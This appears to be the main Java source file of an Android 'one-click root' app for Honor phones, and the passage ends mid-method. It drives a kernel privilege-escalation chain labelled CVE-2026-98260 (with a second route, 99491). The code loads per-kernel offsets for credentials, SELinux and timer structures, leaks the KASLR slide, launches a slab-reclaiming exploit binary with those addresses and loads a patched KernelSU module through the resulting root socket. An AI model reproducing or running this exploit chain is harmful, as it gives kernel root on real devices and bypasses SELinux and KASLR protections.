package com.aiden.honoroneclick;

import android.app.AlertDialog;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.ParcelFileDescriptor;
import android.os.PowerManager;
import android.os.SystemClock;
import android.util.Log;
import android.view.HapticFeedbackConstants;
import android.view.Window;
import android.view.WindowManager;
import android.widget.Toast;

import androidx.activity.ComponentActivity;
import androidx.compose.ui.platform.ComposeView;
import androidx.core.content.FileProvider;
import androidx.core.view.WindowCompat;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.HashMap;
import java.util.Map;
import java.util.concurrent.TimeUnit;

import org.json.JSONArray;
import org.json.JSONObject;

import moe.shizuku.server.IRemoteProcess;
import moe.shizuku.server.IShizukuService;
import rikka.shizuku.Shizuku;
import rikka.shizuku.ShizukuBinderWrapper;

public final class MainActivity extends ComponentActivity implements UiActions {
    private static final int REQ_SHIZUKU = 1001;
    private static final String PREFS = "honeclick_prefs";
    private static final String KEY_LANGUAGE = "language";
    private static final String KEY_ROOT_DONE_UPTIME = "root_done_uptime";
    private static final String KEY_ROOT_DONE_WALL = "root_done_wall";
    private static final String KEY_SOFT_REBOOT_PENDING = "soft_reboot_pending";
    private static final long BOOT_MATCH_TOLERANCE_MS = 2 * 60_000L;
    private static volatile String WORK;
    private static final String CVE_98260_ROOT_SOCKET_PREFIX =
            "/data/local/tmp/cve98260-root-";
    private static final long CVE_98260_QUIET_WAIT_MS = 15_000L;
    private static final long CVE_98260_POLL_INTERVAL_MS = 15_000L;
    private static final long CVE_98260_ROOT_TIMEOUT_MS = 5 * 60_000L;
    private RootManagerSpec manager;
    private static final String SHIZUKU_ASSET_SHA256 =
            "6e273ab0e991c4e79bc8b1bbb9b9dd739ccac1a8712a541a214078886b7b790f";

    private static final class KernelProfile {
        final String id;
        final String kernel;
        final long timerLink;
        final long credLink;
        final long slideSiteLow;
        final long selinuxLink;
        final long userNs;
        final long rootUser;
        final long groups;
        final long ucounts;
        final int kitimerSize;
        final int kitimerNode;
        final int taskCred;
        final int credSize;
        final int taskSize;
        final int slabObjects;
        final int slabPages;
        final String moduleAsset;
        final String symbolsAsset;

        KernelProfile(String id, String kernel, long timerLink, long credLink,
                      long slideSiteLow, long selinuxLink, long userNs,
                      long rootUser, long groups, long ucounts,
                      int kitimerSize, int kitimerNode,
                      int taskCred, int credSize, int taskSize,
                      int slabObjects, int slabPages,
                      String moduleAsset, String symbolsAsset) {
            this.id = id;
            this.kernel = kernel;
            this.timerLink = timerLink;
            this.credLink = credLink;
            this.slideSiteLow = slideSiteLow;
            this.selinuxLink = selinuxLink;
            this.userNs = userNs;
            this.rootUser = rootUser;
            this.groups = groups;
            this.ucounts = ucounts;
            this.kitimerSize = kitimerSize;
            this.kitimerNode = kitimerNode;
            this.taskCred = taskCred;
            this.credSize = credSize;
            this.taskSize = taskSize;
            this.slabObjects = slabObjects;
            this.slabPages = slabPages;
            this.moduleAsset = moduleAsset;
            this.symbolsAsset = symbolsAsset;
        }
    }

    private final Handler ui = new Handler(Looper.getMainLooper());
    private final Shizuku.OnBinderReceivedListener binderReceivedListener = this::refreshShizuku;
    private final Shizuku.OnBinderDeadListener binderDeadListener = this::refreshShizuku;
    private final Shizuku.OnRequestPermissionResultListener permissionResultListener =
            (request, result) -> refreshShizuku();
    private PowerManager.WakeLock wakeLock;
    private UiState uiState;
    private int progressValue = 4;
    private volatile boolean busy;
    private volatile boolean softRebooting;
    private volatile String cve98260RootSocket;
    private volatile boolean rootDoneThisBoot;

    @Override
    protected void onCreate(Bundle state) {
        super.onCreate(state);
        wakeLock = ((PowerManager) getSystemService(POWER_SERVICE))
                .newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "HonorOneClick:run");
        wakeLock.setReferenceCounted(false);
        Window window = getWindow();
        window.setStatusBarColor(Color.TRANSPARENT);
        window.setNavigationBarColor(Color.TRANSPARENT);
        WindowCompat.setDecorFitsSystemWindows(window, false);
        manager = Managers.current(this);
        uiState = new UiState();
        uiState.setManager(manager.getKey(), manager.getDisplayName());
        String savedLanguage = getSharedPreferences(PREFS, MODE_PRIVATE)
                .getString(KEY_LANGUAGE, AppLanguage.ZH.name());
        AppLanguage language = AppLanguage.EN.name().equals(savedLanguage)
                ? AppLanguage.EN : AppLanguage.ZH;
        I18n.setLanguage(language);
        uiState.updateLanguage(language);
        restoreSoftRebootState();
        refreshManagerStatus();
        ComposeView composeView = new ComposeView(this);
        ComposeBridge.attach(composeView, uiState, this);
        setContentView(composeView);
        Shizuku.addBinderReceivedListenerSticky(binderReceivedListener);
        Shizuku.addBinderDeadListener(binderDeadListener);
        Shizuku.addRequestPermissionResultListener(permissionResultListener);
        refreshShizuku();
    }

    @Override
    protected void onResume() {
        super.onResume();
        refreshManagerStatus();
        refreshShizuku();
    }

    @Override
    protected void onDestroy() {
        Shizuku.removeBinderReceivedListener(binderReceivedListener);
        Shizuku.removeBinderDeadListener(binderDeadListener);
        Shizuku.removeRequestPermissionResultListener(permissionResultListener);
        if (wakeLock != null && wakeLock.isHeld()) {
            wakeLock.release();
        }
        super.onDestroy();
    }

    private void refreshManagerStatus() {
        boolean installed = isOfficialManagerInstalled();
        ui.post(() -> {
            if (busy || uiState.getRootReady()) {
                uiState.setManagerInstalled(installed);
                return;
            }
            if (installed) {
                uiState.updateManager("已安装", true, StatusTone.READY);
            } else {
                uiState.updateManager("未安装", false, StatusTone.WARNING);
            }
        });
    }

    private void refreshShizuku() {
        try {
            boolean ping = Shizuku.pingBinder();
            boolean permission = ping && Shizuku.checkSelfPermission()
                    == android.content.pm.PackageManager.PERMISSION_GRANTED;
            if (permission) {
                ui.post(() -> {
                    uiState.updateShizuku("已授权", true, StatusTone.READY);
                    if (!busy && !uiState.getRootReady()) {
                        uiState.setStatus("Shizuku 已就绪",
                                "公开 AIDL 通道可用，可以开始提权流程",
                                StatusTone.READY, true);
                    }
                });
                new Thread(this::refreshKernelProfile, "honor-kernel-profile").start();
                new Thread(this::refreshRootState, "honor-root-state").start();
            } else if (ping) {
                ui.post(() -> {
                    uiState.updateShizuku("待授权", false, StatusTone.WARNING);
                    if (!busy && !uiState.getRootReady()) {
                        uiState.setStatus("等待授权",
                                "Shizuku 服务已发现，请点击 01 授予本应用权限",
                                StatusTone.WARNING, false);
                    }
                });
            } else {
                ui.post(() -> {
                    uiState.updateShizuku("未连接", false, StatusTone.WARNING);
                    if (!busy && !uiState.getRootReady()) {
                        uiState.setStatus("Shizuku 未运行",
                                "先通过无线调试启动原版 Shizuku 服务",
                                StatusTone.WARNING, false);
                    }
                });
            }
        } catch (Throwable t) {
            ui.post(() -> {
                uiState.updateShizuku("异常", false, StatusTone.ERROR);
                if (!busy && !uiState.getRootReady()) {
                    uiState.setStatus("Shizuku 未连接",
                            "无法读取 Shizuku binder",
                            StatusTone.ERROR, false);
                }
            });
        }
    }

    private void requestShizuku() {
        try {
            if (!Shizuku.pingBinder()) {
                openShizukuInstaller();
                return;
            }
            if (Shizuku.checkSelfPermission() !=
                    android.content.pm.PackageManager.PERMISSION_GRANTED) {
                Shizuku.requestPermission(REQ_SHIZUKU);
                log("已请求 Shizuku 权限，请在系统授权页允许。");
            } else {
                refreshShizuku();
                log("Shizuku 权限已就绪。");
            }
        } catch (Throwable t) {
            logError("Shizuku 请求失败：" + t);
        }
    }

    private void openManagerInstaller() {
        try {
            if (isOfficialManagerInstalled()) {
                log("已检测到官方 " + manager.getDisplayName() + " 管理器，签名和版本校验通过。");
                launchPackage(manager.getPackageName());
                return;
            }
            throw new IllegalStateException("已安装的 " + manager.getDisplayName() + " 管理器签名或版本不匹配");
        } catch (Exception missing) {
            try {
                installBundledApk(manager.getApkAsset());
            } catch (Throwable t) {
                logError("无法启动管理器安装器：" + t);
            }
        }
    }

    @Override
    public void onConnectShizuku() {
        requestShizuku();
    }

    @Override
    public void onOpenKernelSu() {
        openManagerInstaller();
    }

    @Override
    public void onStartRoot() {
        getWindow().getDecorView().performHapticFeedback(
                HapticFeedbackConstants.CONFIRM);
        if (uiState.getMatchedKernel() == null) {
            uiState.setStatus("当前内核不在支持列表",
                    UiText.of("当前内核不在支持列表，已禁止启动：%s",
                            uiState.getCurrentKernel()),
                    StatusTone.ERROR, false);
            logError("✗ 当前内核不在支持列表，已禁止启动："
                    + uiState.getCurrentKernel());
            return;
        }
        startPipeline();
    }

    @Override
    public void onSoftReboot() {
        if (busy || softRebooting || !uiState.getRootReady()) return;
        getWindow().getDecorView().performHapticFeedback(
                HapticFeedbackConstants.CONFIRM);
        new AlertDialog.Builder(this)
                .setTitle(I18n.t("04 软重启"))
                .setMessage(I18n.t("软重启只重启 Android 系统服务，不会卸载内核模块；应用会关闭，重新打开后可再次验收 root。"))
                .setPositiveButton(I18n.t("软重启"),
                        (dialog, which) -> performSoftReboot())
                .setNegativeButton(I18n.t("取消"), null)
                .show();
    }

    private void performSoftReboot() {
        if (softRebooting || !uiState.getRootReady()) return;
        softRebooting = true;
        clearSoftRebootPending();
        log("正在软重启：honeclick soft-reboot 脚本");
        uiState.setStatus("正在软重启",
                "正在重启 Android 系统服务…", StatusTone.RUNNING, true);
        new Thread(() -> {
            try {
                stageAsset("soft_reboot.sh",
                        "/data/local/tmp/honeclick_soft_reboot.sh", "755");
                String out = shell(
                        "timeout 90 /system/bin/su -c '"
                                + "setsid sh /data/local/tmp/honeclick_soft_reboot.sh "
                                + ">/data/local/tmp/honeclick-soft.log 2>&1 "
                                + "< /dev/null &' 2>&1");
                String trimmed = out.trim();
                String lower = trimmed.toLowerCase();
                if (lower.contains("permission denied") || lower.contains("not found")
                        || lower.contains("no such file") || lower.contains("operation not permitted")
                        || lower.contains("skip soft_reboot")) {
                    softRebooting = false;
                    logError("软重启失败：" + trimmed);
                    ui.post(() -> uiState.setStatus(
                            "软重启失败", UiText.of("%s", trimmed),
                            StatusTone.ERROR, false));
                    return;
                }
                if (!trimmed.isEmpty()) log(trimmed);
                softRebooting = false;
                ui.post(() -> uiState.setStatus(
                        "软重启命令已发送",
                        "如果系统没有重启，请检查 root 权限。",
                        StatusTone.WARNING, false));
            } catch (Throwable t) {
                softRebooting = false;
                logError("软重启失败：" + t);
                ui.post(() -> uiState.setStatus(
                        "软重启失败", UiText.of("%s", String.valueOf(t)),
                        StatusTone.ERROR, false));
            }
        }, "honor-soft-reboot").start();
    }

    @Override
    public void onSelectExploit(ExploitChoice choice) {
        SupportedKernelSpec spec = uiState.getMatchedKernel();
        if (spec == null) return;
        if (choice != ExploitChoice.AUTO && !spec.getRoutes().contains(choice)) return;
        uiState.setExploitChoice(choice);
        log("利用链选择：" + choice.getLabel());
    }

    private void refreshKernelProfile() {
        try {
            if (!Shizuku.pingBinder() || Shizuku.checkSelfPermission()
                    != android.content.pm.PackageManager.PERMISSION_GRANTED)
                return;
            String kernel = probe("uname -r").trim();
            if (kernel.isEmpty())
                return;
            ui.post(() -> {
                uiState.updateKernel(kernel);
                if (SupportedKernels.find(kernel) == null) {
                    uiState.setStatus("当前内核不在支持列表",
                            UiText.of("当前内核不在支持列表，已禁止启动：%s", kernel),
                            StatusTone.ERROR, false);
                }
            });
        } catch (Throwable ignored) {
        }
    }

    private boolean isSameBoot(long savedUptime, long savedWall) {
        if (savedUptime <= 0L || savedWall <= 0L) return false;
        long uptimeDelta = SystemClock.elapsedRealtime() - savedUptime;
        long wallDelta = System.currentTimeMillis() - savedWall;
        return uptimeDelta >= 0
                && Math.abs(uptimeDelta - wallDelta) <= BOOT_MATCH_TOLERANCE_MS;
    }

    private void restoreSoftRebootState() {
        SharedPreferences prefs = getSharedPreferences(PREFS, MODE_PRIVATE);
        boolean sameBoot = isSameBoot(
                prefs.getLong(KEY_ROOT_DONE_UPTIME, -1L),
                prefs.getLong(KEY_ROOT_DONE_WALL, -1L));
        if (!sameBoot) {
            prefs.edit()
                    .remove(KEY_ROOT_DONE_UPTIME)
                    .remove(KEY_ROOT_DONE_WALL)
                    .remove(KEY_SOFT_REBOOT_PENDING)
                    .apply();
            rootDoneThisBoot = false;
            uiState.setSoftRebootPending(false);
            return;
        }
        rootDoneThisBoot = true;
        uiState.setSoftRebootPending(
                prefs.getBoolean(KEY_SOFT_REBOOT_PENDING, false));
    }

    /**
     * The soft reboot prompt is only meaningful for the first root in a kernel
     * boot. A soft reboot keeps the kernel uptime, so the saved marker stays
     * valid until a full reboot resets it.
     */
    private void markFirstRootOfBoot() {
        if (rootDoneThisBoot) return;
        rootDoneThisBoot = true;
        getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                .putLong(KEY_ROOT_DONE_UPTIME, SystemClock.elapsedRealtime())
                .putLong(KEY_ROOT_DONE_WALL, System.currentTimeMillis())
                .putBoolean(KEY_SOFT_REBOOT_PENDING, true)
                .apply();
        ui.post(() -> uiState.setSoftRebootPending(true));
    }

    private void clearSoftRebootPending() {
        getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                .putBoolean(KEY_SOFT_REBOOT_PENDING, false)
                .apply();
        ui.post(() -> uiState.setSoftRebootPending(false));
    }

    private void refreshRootState() {
        try {
            if (busy || uiState.getRootReady()) return;
            if (!Shizuku.pingBinder() || Shizuku.checkSelfPermission()
                    != android.content.pm.PackageManager.PERMISSION_GRANTED)
                return;
            String live = probe("grep -qi kernelsu /proc/modules && echo LIVE || echo OFF").trim();
            if (!"LIVE".equals(live)) return;
            String id = probe("timeout 5 /system/bin/su -c id 2>/dev/null").trim();
            if (!id.contains("uid=0(root)")) return;
            if (!rootDoneThisBoot) {
                // Root was already live before this app started (e.g. after an
                // update); it is not a fresh first root, so no soft reboot prompt.
                rootDoneThisBoot = true;
                getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                        .putLong(KEY_ROOT_DONE_UPTIME, SystemClock.elapsedRealtime())
                        .putLong(KEY_ROOT_DONE_WALL, System.currentTimeMillis())
                        .putBoolean(KEY_SOFT_REBOOT_PENDING, false)
                        .apply();
            }
            ui.post(() -> {
                if (busy || uiState.getRootReady()) return;
                uiState.setRootReady(true);
                uiState.updateManager("运行中", isOfficialManagerInstalled(), StatusTone.SUCCESS);
                uiState.setStatus("Root 已就绪",
                        "复用本次启动已加载的模块",
                        StatusTone.SUCCESS, true);
                log("检测到已加载的 " + manager.getDisplayName() + " 模块，root 仍可用");
            });
        } catch (Throwable ignored) {
        }
    }

    @Override
    public void onClearLogs() {
        uiState.clearLogs();
    }
    @Override
    public void onSelectManager(String key) {
        if (busy) return;
        manager = Managers.select(this, key);
        uiState.setManager(manager.getKey(), manager.getDisplayName());
        refreshManagerStatus();
        log("已切换管理器：" + manager.getDisplayName());
    }

    @Override
    public void onToggleLanguage() {
        AppLanguage next = uiState.getLanguage() == AppLanguage.ZH
                ? AppLanguage.EN : AppLanguage.ZH;
        I18n.setLanguage(next);
        uiState.updateLanguage(next);
        getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                .putString(KEY_LANGUAGE, next.name()).apply();
    }

    private void installBundledApk(String assetName) throws Exception {
        boolean shizuku = "ShizukuManager.apk".equals(assetName);
        byte[] expected = hexToBytes(shizuku
                ? SHIZUKU_ASSET_SHA256 : manager.getApkSha256());
        MessageDigest digest = MessageDigest.getInstance("SHA-256");
        File directory = new File(getCacheDir(), "installer");
        if (!directory.exists() && !directory.mkdirs())
            throw new IllegalStateException("无法创建安装缓存目录");
        File apk = new File(directory,
                shizuku ? "ShizukuManager.apk" : "manager.apk");
        try (InputStream in = getAssets().open(assetName);
             OutputStream out = new FileOutputStream(apk)) {
            byte[] b = new byte[65536];
            int n;
            while ((n = in.read(b)) > 0) {
                out.write(b, 0, n);
                digest.update(b, 0, n);
            }
            out.flush();
        }
        if (!MessageDigest.isEqual(expected, digest.digest())) {
            apk.delete();
            throw new IllegalStateException((shizuku ? "Shizuku" : manager.getDisplayName())
                    + " 安装包校验失败");
        }
        Uri uri = FileProvider.getUriForFile(
                this, getPackageName() + ".fileprovider", apk);
        Intent prompt = new Intent(Intent.ACTION_VIEW)
                .setDataAndType(uri, "application/vnd.android.package-archive")
                .addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION
                        | Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(prompt);
        log("已打开系统安装页，请确认安装官方 "
                + (shizuku ? "Shizuku" : manager.getDisplayName()) + "。");
    }

    private boolean isOfficialManagerInstalled() {
        try {
            PackageInfo info = getPackageManager().getPackageInfo(
                    manager.getPackageName(), PackageManager.GET_SIGNING_CERTIFICATES);
            if (info.getLongVersionCode() != manager.getVersionCode()
                    || info.signingInfo == null
                    || info.signingInfo.getApkContentsSigners() == null
                    || info.signingInfo.getApkContentsSigners().length == 0)
                return false;
            byte[] cert = info.signingInfo.getApkContentsSigners()[0].toByteArray();
            String actual = toHex(MessageDigest.getInstance("SHA-256").digest(cert));
            return manager.getCertSha256().equals(actual);
        } catch (Throwable ignored) {
            return false;
        }
    }

    private void openShizukuInstaller() {
        try {
            getPackageManager().getPackageInfo("moe.shizuku.privileged.api", 0);
            launchPackage("moe.shizuku.privileged.api");
            log("已打开 Shizuku。请先在 Shizuku 中启动服务，然后回来授权本应用。");
        } catch (Exception missing) {
            try {
                installBundledApk("ShizukuManager.apk");
            } catch (Throwable t) {
                logError("无法启动 Shizuku 安装器：" + t);
            }
        }
    }

    private void startPipeline() {
        if (busy) return;
        busy = true;
        progress(6);
        uiState.clearLogs();
        uiState.resetStages();
        uiState.setRootReady(false);
        uiState.setBusy(true);
        uiState.setStatus("正在验证环境", "检查设备、内核与 Shizuku 状态",
                StatusTone.RUNNING, false);
        setKernelState("检查中", StatusTone.RUNNING);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        log("开始执行。完整流程最长可能需要 5-10 分钟，屏幕已保持常亮。");
        wakeLock.acquire(30 * 60 * 1000L);
        new Thread(this::pipeline, "honor-oneclick").start();
    }

    private String probe(String command) {
        try {
            Process p = shellProcess(command);
            try (OutputStream ignored = p.getOutputStream()) {
            }
            String out = readAll(p.getInputStream());
            String err = readAll(p.getErrorStream());
            p.waitFor();
            return out + err;
        } catch (Throwable t) {
            return "";
        }
    }

    private void pipeline() {
        try {
            if (!Shizuku.pingBinder())
                throw new IllegalStateException("Shizuku 未运行，请先启动服务");
            if (Shizuku.checkSelfPermission() !=
                    android.content.pm.PackageManager.PERMISSION_GRANTED)
                throw new IllegalStateException("Shizuku 权限未授予");
            stage("检查设备", 14);
            String kernel = shell("uname -r").trim();
            String model = shell("getprop ro.product.model").trim();
            String device = shell("getprop ro.product.device").trim();
            ui.post(() -> uiState.updateKernel(kernel));
            if (SupportedKernels.find(kernel) == null) {
                String message = "当前内核不在支持列表，已禁止启动：" + kernel;
                logError("✗ " + message);
                ui.post(() -> {
                    uiState.failCurrentStage();
                    uiState.setStatus("当前内核不在支持列表",
                            UiText.of("当前内核不在支持列表，已禁止启动：%s", kernel),
                            StatusTone.ERROR, false);
                });
                return;
            }
            log("model=" + model + " device=" + device + " kernel=" + kernel);
            log("实际内核：" + kernel + "；自动路由："
                    + SupportedKernels.recommendedFor(kernel).getLabel());

            ExploitChoice requested = uiState.getExploitChoice();
            ExploitChoice route = resolveExploit(kernel, requested);
            log("最终利用链：" + route.getLabel());

            setSystemStatus(UiText.of("正在准备提权"),
                    UiText.of("已选择 %s 利用链", route.getLabel()),
                    StatusTone.RUNNING, false);
            stage("准备公共组件", 24);
            prepareWorkDirectory();
            stageCommonAssets();

            stage("检查已有 " + manager.getDisplayName(), 34);
            boolean moduleLive = shell(
                    "grep -qi kernelsu /proc/modules && echo LIVE || echo OFF").contains("LIVE");
            setKernelState(moduleLive ? "模块已加载" : "模块未加载",
                    moduleLive ? StatusTone.READY : StatusTone.IDLE);
            String existingUid = moduleLive
                    ? shell("timeout 15 /system/bin/su -c 'id -u' 2>/dev/null || true").trim()
                    : "";
            log("module=" + (moduleLive ? "Live" : "未加载")
                    + " existing su uid=" + emptyAsUnknown(existingUid));
            if (moduleLive && !"0".equals(existingUid))
                setKernelState("需初始化", StatusTone.WARNING);
            if (moduleLive) {
                stage("复用现有 " + manager.getDisplayName(), 72);
                setSystemStatus(UiText.of("正在接管 %s", manager.getDisplayName()),
                        UiText.of("复用本次启动已加载的模块"),
                        StatusTone.RUNNING, false);
                String grant = initializeKernelSU();
                log(grant.trim());
                finishRoot(route, true);
                return;
            }

            if (route == ExploitChoice.CVE_98260) {
                runCve98260Pipeline(kernel);
            } else if (route == ExploitChoice.CVE_99491) {
                runCve99491Pipeline(kernel);
            } else {
                runCve98260Pipeline(kernel);
            }
            finishRoot(route, false);
        } catch (Throwable t) {
            setKernelState("未就绪", StatusTone.ERROR);
            ui.post(() -> uiState.failCurrentStage());
            ui.post(() -> {
                uiState.setStatus("提权未完成",
                        "查看日志；若已进入 98260 内存回收阶段，不要立即重试，先重启设备",
                        StatusTone.ERROR, false);
            });
            logError("✗ " + t);
        } finally {
            busy = false;
            ui.post(() -> {
                uiState.setBusy(false);
                getWindow().clearFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
                if (wakeLock != null && wakeLock.isHeld()) {
                    wakeLock.release();
                }
            });
        }
    }

    private ExploitChoice resolveExploit(String kernel, ExploitChoice requested) {
        SupportedKernelSpec spec = SupportedKernels.find(kernel);
        if (spec == null)
            throw new IllegalStateException(
                    I18n.t("当前内核不在支持列表，已禁止启动：") + kernel);
        if (requested == ExploitChoice.AUTO)
            return spec.getPreferredRoute();
        if (!spec.getRoutes().contains(requested))
            throw new IllegalStateException(
                    I18n.t("当前内核不支持所选利用链：") + requested.getLabel());
        return requested;
    }

    private void stageCommonAssets() throws Exception {
        stageAsset("ksu_grant", WORK + "/ksu_grant", "755");
        stageAsset("ksu_grant.sh", WORK + "/ksu_grant.sh", "755");
        stageAsset("root_stage.sh", WORK + "/root_stage.sh", "755");
        stageAsset(manager.getKsudAsset(), WORK + "/ksud", "755");
    }

    private KernelProfile findKernelProfile(String kernel) throws Exception {
        JSONObject root = new JSONObject(new String(
                readAsset("exploit-profiles.json"), StandardCharsets.UTF_8));
        JSONArray profiles = root.getJSONArray("profiles");
        for (int i = 0; i < profiles.length(); i++) {
            JSONObject p = profiles.getJSONObject(i);
            if (!kernel.equals(p.getString("kernel"))) continue;
            if (p.has("vulnerable") && !p.getBoolean("vulnerable"))
                throw new IllegalStateException("该内核配置未通过漏洞路径检查：" + kernel);
            return profileFromJson(p);
        }
        throw new IllegalStateException(
                "没有与实际内核匹配的 98260 配置：" + kernel);
    }

    private KernelProfile profileFromJson(JSONObject p) throws Exception {
        return new KernelProfile(
                p.getString("id"),
                p.getString("kernel"),
                Long.parseUnsignedLong(p.getString("timer_link")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("cred_link")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("slide_site_low")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("selinux_link")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("user_ns")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("root_user")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("groups")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("ucounts")
                        .replaceFirst("^0x", ""), 16),
                p.getInt("kitimer_size"),
                p.getInt("kitimer_node"),
                p.getInt("task_cred"),
                p.getInt("cred_size"),
                p.optInt("task_size", 0),
                p.getInt("slab_objects"),
                p.getInt("slab_pages"),
                p.getString("module_asset"),
                p.getString("symbols_asset"));
    }

    private void runCve98260Pipeline(String kernel) throws Exception {
        KernelProfile profile = findKernelProfile(kernel);
        log("98260 内核配置：" + profile.id + " · " + kernel);
        stage("准备 CVE-2026-98260 组件");
        String legacyProfile = profile.id.substring(profile.id.lastIndexOf('-') + 1);
        String moduleAsset = manager.getLegacyLkm().getOrDefault(legacyProfile, profile.moduleAsset);
        String symbolsAsset = manager.getLegacySyms().getOrDefault(legacyProfile, profile.symbolsAsset);
        for (String name : new String[]{"cve98260_plant", "cve98260_slide",
                "cve98260_su", "cve98260_module"}) {
            stageAsset(name, WORK + "/" + name, "755");
        }

        String activeSocket = findReusableCve98260RootSocket();
        boolean reuseRoot = activeSocket != null;
        cve98260RootSocket = reuseRoot
                ? activeSocket
                : CVE_98260_ROOT_SOCKET_PREFIX
                        + Long.toHexString(System.nanoTime()) + ".sock";
        if (reuseRoot) {
            log("发现本次启动已有的 98260 root 通道，直接复用：" + cve98260RootSocket);
        } else {
            log("98260 socket=" + cve98260RootSocket);
            String parked = probe("pidof cve98260_plant 2>/dev/null").trim();
            if (!parked.isEmpty())
                throw new IllegalStateException(
                        "检测到已有 98260 进程（pid " + parked + "）但 root 通道不可用；请重启设备，不要重复启动");
            log("98260 CLI 等价路径：跳过预检，启动后静默等待。");
        }

        stage("抓取 98260 KASLR");
        String probeOut = shell("cd " + WORK + " && ./cve98260_slide"
                + " --site-low " + hex(profile.slideSiteLow));
        long slide = parseCve98260Slide(probeOut, profile.timerLink);
        log("98260 slide=" + hex(slide));

        if (!reuseRoot) {
            stage("启动 CVE-2026-98260");
            setSystemStatus("正在获取 Root", "98260 正在回收 timer slab，可能持续数分钟", false);
            String start = shell("cd " + WORK
                    + " && if ! rm -f cve98260.log '" + cve98260RootSocket
                    + "'"
                    + "; then echo ROOT_SOCKET_CLEAN_FAILED; exit 1; fi"
                    + " && (PC98260_SOCK='" + cve98260RootSocket
                    + "' /system/bin/setsid ./cve98260_plant --slide " + hex(slide)
                    + " --timer-link " + hex(profile.timerLink)
                    + " --cred-link " + hex(profile.credLink)
                                        + " --selinux-link " + hex(profile.selinuxLink)
                    + " --user-ns " + hex(profile.userNs)
                    + " --root-user " + hex(profile.rootUser)
                    + " --groups " + hex(profile.groups)
                    + " --ucounts " + hex(profile.ucounts)
                    + " --kitimer-size " + profile.kitimerSize
                    + " --kitimer-node " + profile.kitimerNode
                    + (profile.taskSize > 0
                            ? " --task-size " + profile.taskSize : "")
                    + " --task-cred " + profile.taskCred
                    + " --cred-size " + profile.credSize
                    + " --slab-objects " + profile.slabObjects
                    + " --slab-pages " + profile.slabPages
                    + " --padding-timers 4096"
                    + " > cve98260.log 2>&1 < /dev/null & echo STARTED)");
            log(start.trim());
            if (start.contains("ROOT_SOCKET_CLEAN_FAILED")
                    || !start.contains("STARTED"))
                throw new IllegalStateException(
                        "98260 启动失败：残留 root Socket 无法清理，请重启设备后重试");
            waitForCve98260Root();
        }

        stage("生成 " + manager.getDisplayName() + " 模块");
        byte[] template = readAsset(moduleAsset);
        Map<String, Long> symbols = loadSymbols(symbolsAsset);
        byte[] module = patchModule(template, symbols, slide);
        stageBytes("ksu-patched.ko", module, "644");

        stage("加载 " + manager.getDisplayName() + " 模块");
        boolean moduleLive = shell(
                "grep -qi kernelsu /proc/modules && echo LIVE || echo OFF")
                .contains("LIVE");
        if (!moduleLive) {
            String load = shell(cve98260SuCommand("-c '"
                    + WORK + "/cve98260_module " + WORK + "/ksu-patched.ko'"));
            log(load.trim());
        } else {
            log(manager.getDisplayName() + " 模块已处于加载状态，跳过 finit_module。");
        }
        if (!waitForKernelSuModule())
            throw new IllegalStateException(manager.getDisplayName() + " 模块加载失败");
        setKernelState("模块已加载", StatusTone.READY);

        // KernelSU 会把 SELinux 恢复为 Enforcing。此后的 bootstrap socket
        // 可能不再可由 shell 连接，收尾必须只走 KernelSU 的 su 通道。
        stage("初始化 " + manager.getDisplayName() + " 用户态");
        String grant = initializeKernelSU();
        log(grant.trim());
    }

    private long parseCve98260Slide(String text, long timerLink) {
        long found = 0;
        for (String line : text.split("\\r?\\n")) {
            int at = line.indexOf("site=");
            if (at < 0) continue;
            String token = line.substring(at + 5).split("\\s+")[0];
            try {
                long site = Long.parseUnsignedLong(
                        token.replaceFirst("^0x", ""), 16);
                long slide = site - timerLink;
                if (slide > 0 && (slide & 0xfffL) == 0) {
                    found = slide;
                    log("slide leak: " + line.trim());
                }
            } catch (NumberFormatException ignored) {
            }
        }
        if (found == 0)
            throw new IllegalStateException("98260 KASLR 探针没有得到有效 site");
        return found;
    }

    private boolean waitForKernelSuModule() throws Exception {
        for (int i = 0; i < 20; i++) {
            if (shell("grep -qi kernelsu /proc/modules && echo LIVE || echo OFF")
                    .contains("LIVE"))
                return true;
            Thread.sleep(500);
        }
        return false;
    }

    private String findReusableCve98260RootSocket() throws Exception {
        String sockets = probe("cat /proc/net/unix 2>/dev/null | tr ' ' '\\n'"
                + " | grep '^" + CVE_98260_ROOT_SOCKET_PREFIX
                + "' | sort -u").trim();
        if (sockets.isEmpty())
            return null;
        for (String path : sockets.split("\\r?\\n")) {
            if (!isSafeCve98260SocketPath(path)) continue;
            String uid = probe("PC98260_SOCK='" + path + "' "
                    + WORK + "/cve98260_su -c 'id -u' 2>/dev/null").trim();
            if ("0".equals(uid))
                return path;
        }
        throw new IllegalStateException(
                "检测到活动中的 98260 rootd，但 root 通道不可用；请重启设备后重试");
    }

    private String cve98260SuCommand(String arguments) {
        return "PC98260_SOCK='" + cve98260RootSocket + "' "
                + WORK + "/cve98260_su " + arguments;
    }

    private static boolean isSafeCve98260SocketPath(String path) {
        return path != null
                && path.length() < 108
                && path.matches("^/data/local/tmp/cve98260-root[-A-Za-z0-9_.]*\\.sock$");
    }

    private void waitForCve98260Root() throws Exception {
